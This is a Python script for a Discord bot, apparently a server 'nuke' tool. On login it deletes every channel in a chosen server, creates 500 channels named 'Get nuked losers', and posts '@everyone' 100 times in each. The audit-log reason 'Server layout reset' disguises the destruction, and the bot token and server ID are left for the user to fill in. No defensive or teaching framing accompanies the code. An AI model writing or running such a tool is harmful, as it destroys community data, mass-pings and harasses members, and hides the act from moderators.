import asyncio
import discord

intents = discord.Intents.default()
intents.guilds = True

client = discord.Client(intents=intents)

TOKEN = "Paste your bot token here"
GUILD_ID = 

async def delete_channel_safe(channel):
    try:
        await channel.delete(reason="Server layout reset")
        print(f"Deleted: {channel.name}")
    except discord.Forbidden:
        print(f"Missing permissions: {channel.name}")
    except discord.HTTPException as e:
        print(f"Failed to delete {channel.name}: {e}")

async def create_and_spam_channel(guild, name):
    try:
        new_channel = await guild.create_text_channel(name, reason="Server layout reset")
        print(f"Created: {new_channel.name}")
        
        for _ in range(100):
            await new_channel.send("@everyone")
            await asyncio.sleep(0.5)
            
    except discord.Forbidden:
        print("Missing permissions to create channels or send messages.")
    except discord.HTTPException as e:
        print(f"Failed in channel operation: {e}")

@client.event
async def on_ready():
    print(f"Logged in as {client.user}")
    guild = client.get_guild(GUILD_ID)
    
    if not guild:
        print("Server not found. Check your Guild ID.")
        await client.close()
        return

    delete_tasks = [delete_channel_safe(channel) for channel in guild.channels]
    await asyncio.gather(*delete_tasks)

    create_tasks = [create_and_spam_channel(guild, f"Get nuked losers ") for i in range(500)]
    await asyncio.gather(*create_tasks)

    print("Finished tasks.")
    await client.close()

client.run(TOKEN)
